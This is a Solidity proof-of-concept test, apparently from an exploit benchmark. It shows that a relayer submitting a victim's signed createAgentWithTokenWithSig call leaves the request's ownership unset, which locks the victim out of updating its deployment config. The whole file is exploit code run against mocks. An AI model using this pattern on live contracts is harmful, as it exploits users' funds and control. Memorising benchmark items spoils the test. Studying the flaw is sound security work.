// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L04_r1 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 constant PROJECT_ID_1 = bytes32(uint256(1));
    bytes32 constant PROJECT_ID_2 = bytes32(uint256(2));
    uint256 constant VICTIM_PK = 0xA11CE;

    address victim;
    address relayer;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        relayer = address(0xB0B);

        mockToken.mint(victim, 1000);

        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "before probe failed");

        bytes32 req2 = _attack();

        bool okAfter = _afterProbe(req2);
        assertFalse(okAfter, "after probe should fail (ownership unset)");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000);
    }

    function _beforeProbe() private returns (bool) {
        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(
            PROJECT_ID_1, "proposal1", WORKER, "url1", address(mockToken)
        );

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)")),
            address(mockToken),
            PROJECT_ID_1,
            req1,
            "newConfig1"
        );

        vm.startPrank(victim);
        bool ok = _probe("updateConfig", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function _attack() private returns (bytes32) {
        string memory proposal2 = "proposal2";
        string memory url2 = "url2";

        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID_2, proposal2, url2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        return blueprint.createAgentWithTokenWithSig(
            PROJECT_ID_2, proposal2, WORKER, url2, address(mockToken), sig
        );
    }

    function _afterProbe(bytes32 req2) private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)")),
            address(mockToken),
            PROJECT_ID_2,
            req2,
            "newConfig2"
        );

        vm.startPrank(victim);
        bool ok = _probe("updateConfig", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }
}
